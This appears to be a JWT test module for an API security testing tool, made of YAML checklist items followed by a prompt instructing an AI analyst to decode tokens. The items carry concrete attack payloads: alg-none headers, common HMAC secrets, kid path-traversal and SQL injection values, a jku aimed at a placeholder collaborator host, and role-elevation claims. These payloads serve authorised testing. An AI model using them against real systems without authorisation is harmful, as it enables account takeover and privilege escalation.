---
id: jwt
name: JSON Web Token
version: 1
owasp: ["API2:2023", "WSTG-SESS-10"]
match:
  any:
    - request.header: 'Authorization: (?i)bearer\s+eyJ'
    - request.header: 'Cookie: eyJ[A-Za-z0-9_-]+\.'
    - request.body_matches: 'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.'
    - response.body_matches: '"(access_token|id_token|refresh_token|jwt)"\s*:\s*"eyJ'
references:
  - https://portswigger.net/web-security/jwt
checklist:
  - id: alg-none
    title: Unsigned token accepted (alg none)
    rationale: The oldest JWT flaw and still present wherever a library's verify call was
      passed the algorithm from the token itself.
    impact: 5
    effort: 1
    likelihood: 0.25
    where: "the token, wherever the request carries it - usually the Authorization header or a cookie"
    expect: "A token with alg none and no signature gets the same 2xx as the real token."
    payloads:
      - {name: alg none, value: "{\"alg\":\"none\",\"typ\":\"JWT\"}"}
      - {name: alg None, value: "{\"alg\":\"None\",\"typ\":\"JWT\"}"}
      - {name: alg nOnE, value: "{\"alg\":\"nOnE\",\"typ\":\"JWT\"}"}
      - {name: empty signature, value: "(keep header and payload, delete the signature, keep the trailing dot)"}
  - id: signature-not-checked
    title: Signature is not verified at all
    rationale: Cheapest test available, and a surprising number of internal APIs decode
      without verifying.
    impact: 5
    effort: 1
    likelihood: 0.25
    where: "the token, wherever the request carries it - usually the Authorization header or a cookie"
    expect: "A token with edited claims and the old or a garbage signature is accepted."
    payloads:
      - {name: flip one char, value: "(change the last character of the signature)"}
      - {name: strip signature, value: "(truncate at the second dot)"}
  - id: algorithm-confusion
    title: RS256 verified as HS256 using the public key
    rationale: If the verifier picks the algorithm from the header, a public key becomes a
      signing secret.
    impact: 5
    effort: 3
    likelihood: 0.2
    where: "the token, wherever the request carries it - usually the Authorization header or a cookie"
    expect: "A token signed with HS256 using the server's public key is accepted."
    payloads:
      - {name: switch to HS256, value: "{\"alg\":\"HS256\",\"typ\":\"JWT\"}"}
  - id: weak-secret
    title: HMAC secret is guessable
    impact: 5
    effort: 2
    likelihood: 0.3
    where: "the token, wherever the request carries it - usually the Authorization header or a cookie"
    expect: "The HMAC secret is recovered offline from a captured token, and tokens signed with it are accepted."
    payloads:
      - {name: common secret, value: "secret"}
      - {name: common secret, value: "changeme"}
      - {name: common secret, value: "your-256-bit-secret"}
      - {name: common secret, value: "supersecret"}
  - id: header-injection
    title: kid, jku, x5u or jwk points somewhere you control
    rationale: These header parameters tell the verifier where to find the key. If they are
      honoured without an allow-list, you supply the key.
    impact: 5
    effort: 2
    likelihood: 0.3
    where: "the token, wherever the request carries it - usually the Authorization header or a cookie"
    expect: "The server fetches a key from the kid, jku or x5u you supplied - a hit on your listener - or trusts an embedded jwk."
    payloads:
      - {name: kid path traversal, value: "{\"kid\":\"../../../../dev/null\",\"alg\":\"HS256\"}"}
      - {name: kid sql, value: "{\"kid\":\"x' UNION SELECT 'key\",\"alg\":\"HS256\"}"}
      - {name: jku to collaborator, value: "{\"jku\":\"https://COLLABORATOR/jwks.json\",\"alg\":\"RS256\"}"}
      - {name: embedded jwk, value: "{\"jwk\":{\"kty\":\"RSA\",\"n\":\"...\",\"e\":\"AQAB\"},\"alg\":\"RS256\"}"}
  - id: claim-tampering
    title: Claims are trusted after decoding
    rationale: Once you can sign, or if signing is not checked, every claim is an input.
    impact: 5
    effort: 1
    likelihood: 0.5
    where: "the token, wherever the request carries it - usually the Authorization header or a cookie"
    expect: "A changed sub, role or tenant claim is honoured."
    payloads:
      - {name: elevate role, value: "{\"role\":\"admin\"}"}
      - {name: elevate flag, value: "{\"isAdmin\":true}"}
      - {name: swap subject, value: "{\"sub\":\"{victim}\"}"}
      - {name: extend expiry, value: "{\"exp\":9999999999}"}
  - id: lifetime-and-revocation
    title: Expiry is long, or revocation does not work
    rationale: A stolen token that outlives the logout that was supposed to kill it.
    impact: 3
    effort: 1
    likelihood: 0.7
    where: "the token, wherever the request carries it - usually the Authorization header or a cookie"
    expect: "A token still works long after it should have expired, or after logout or a password change."
    payloads:
      - {name: replay after logout, value: "(log out, then reuse the token)"}
---

You are analysing traffic that carries a **JWT**.

Decode the tokens you were given and work from what is actually in them:

1. **Read the header.** Name the real `alg` and whether a `kid`, `jku`, `x5u` or `jwk` is
   present. Those four are the difference between a theoretical test and a concrete one.
2. **Read the payload.** List the claims that look authorization-relevant - `role`, `scope`,
   `admin`, `tenant`, `sub`. Those are the claims worth tampering with; the rest are noise.
3. **Check the lifetime.** Compare `iat` and `exp` if both are present and say how long the
   token lives.

Do not claim a signature is unverified without testing it - that is a test to perform, not
an observation. Report only what the token's contents support, and quote the decoded header
verbatim.
